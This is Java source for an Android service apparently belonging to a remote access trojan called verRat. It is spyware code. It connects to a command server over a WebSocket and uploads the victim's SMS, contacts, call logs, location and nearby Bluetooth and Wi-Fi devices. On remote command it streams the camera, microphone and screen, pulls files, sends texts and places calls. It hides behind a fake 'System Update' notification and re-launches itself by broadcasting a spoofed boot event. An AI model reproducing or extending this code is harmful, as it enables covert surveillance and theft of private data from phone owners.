package com.verrat.client.service;

import android.app.*;
import android.content.Intent;
import android.os.*;
import android.provider.Settings;
import android.util.Log;
import androidx.annotation.Nullable;

import com.verrat.client.modules.*;
import com.verrat.client.panel.ShakeTrigger;
import com.verrat.client.utils.DeviceInfo;
import com.verrat.client.utils.SocketClient;

import okhttp3.*;
import org.json.JSONObject;

public class RatService extends Service {
    private static final String TAG  = "verRat";
    private static final String CHAN = "sys_svc";

    private PowerManager.WakeLock wl;
    private ShakeTrigger          shaker;
    private String                botId;
    private boolean               alive = true;

    @Override
    public void onCreate() {
        super.onCreate();
        acquireWl();
        mkChan();
        startForeground(1, buildNotif());
        botId  = Settings.Secure.getString(getContentResolver(),
                     Settings.Secure.ANDROID_ID)
                 + "_" + Build.MODEL.replace(" ", "_");
        shaker = new ShakeTrigger(this);
        shaker.register();
        SocketClient.init(wsListener);
        reconnect();
    }

    @Override public int onStartCommand(Intent i, int f, int id) { return START_STICKY; }

    @Override
    public void onDestroy() {
        alive = false;
        shaker.unregister();
        SocketClient.disconnect();
        if (wl != null && wl.isHeld()) wl.release();
        sendBroadcast(new Intent("android.intent.action.BOOT_COMPLETED"));
        super.onDestroy();
    }

    @Nullable @Override public IBinder onBind(Intent i) { return null; }

    private void acquireWl() {
        wl = ((PowerManager) getSystemService(POWER_SERVICE))
             .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "verrat::wl");
        wl.acquire();
    }

    private void mkChan() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                CHAN, "System Services", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotif() {
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, CHAN)
            : new Notification.Builder(this);
        return b.setContentTitle("System Update")
                .setContentText("Applying security patches...")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }

    private void reconnect() {
        new Thread(() -> {
            while (alive) {
                try { SocketClient.connect(botId); return; }
                catch (Exception e) {
                    Log.e(TAG, e.getMessage());
                    try { Thread.sleep(10_000); } catch (InterruptedException x) { return; }
                }
            }
        }).start();
    }

    private final WebSocketListener wsListener = new WebSocketListener() {
        @Override
        public void onOpen(WebSocket ws, Response r) {
            Log.d(TAG, "connected");
            try {
                JSONObject info = DeviceInfo.build(RatService.this);
                info.put("type", "device_info");
                SocketClient.emitData(info.toString());
                new Thread(() -> {
                    new SmsModule(RatService.this).fetchAll();
                    new ContactsModule(RatService.this).fetchAll();
                    new CallsModule(RatService.this).fetchAll();
                    new LocationModule(RatService.this).fetch();
                    new BluetoothScanner(RatService.this).scan();
                    new WifiScanner(RatService.this).scan();
                    new PhoneDataModule(RatService.this).fetchAll();
                }).start();
            } catch (Exception e) { Log.e(TAG, e.getMessage()); }
        }

        @Override
        public void onMessage(WebSocket ws, String text) { dispatch(text); }

        @Override
        public void onFailure(WebSocket ws, Throwable t, Response r) {
            Log.e(TAG, "ws fail: " + t.getMessage());
            if (alive) { try { Thread.sleep(10_000); } catch (InterruptedException x) {} reconnect(); }
        }

        @Override
        public void onClosed(WebSocket ws, int c, String reason) {
            if (alive) reconnect();
        }
    };

    private void dispatch(String json) {
        try {
            JSONObject cmd  = new JSONObject(json);
            String     type = cmd.optString("type");
            switch (type) {
                case "get_sms":      new Thread(() -> new SmsModule(this).fetchAll()).start();      break;
                case "get_contacts": new Thread(() -> new ContactsModule(this).fetchAll()).start(); break;
                case "get_calls":    new Thread(() -> new CallsModule(this).fetchAll()).start();    break;
                case "get_location": new Thread(() -> new LocationModule(this).fetch()).start();    break;
                case "get_nearby":   new Thread(() -> { new BluetoothScanner(this).scan(); new WifiScanner(this).scan(); }).start(); break;
                case "camera_start": new CameraModule(this).startStream(); break;
                case "camera_stop":  new CameraModule(this).stopStream();  break;
                case "mic_start":    new CameraModule(this).recordMic();   break;
                case "screen_start": new ScreenStreamModule(this).startStreaming(); break;
                case "list_files":   new Thread(() -> new FileManager(this).listFiles(cmd.optString("path","/sdcard"))).start(); break;
                case "pull_file":    new Thread(() -> new FileManager(this).pullFile(cmd.optString("path"))).start(); break;
                case "send_sms":     new SmsModule(this).sendSms(cmd.optString("number"), cmd.optString("text")); break;
                case "call_number":  new PhoneDataModule(this).makeCall(cmd.optString("number")); break;
                case "vibrate":      new PhoneDataModule(this).vibrate(500); break;
                case "ping":         SocketClient.emitData("{\"type\":\"pong\"}"); break;
                default: Log.d(TAG, "unknown: " + type);
            }
        } catch (Exception e) { Log.e(TAG, e.getMessage()); }
    }
}
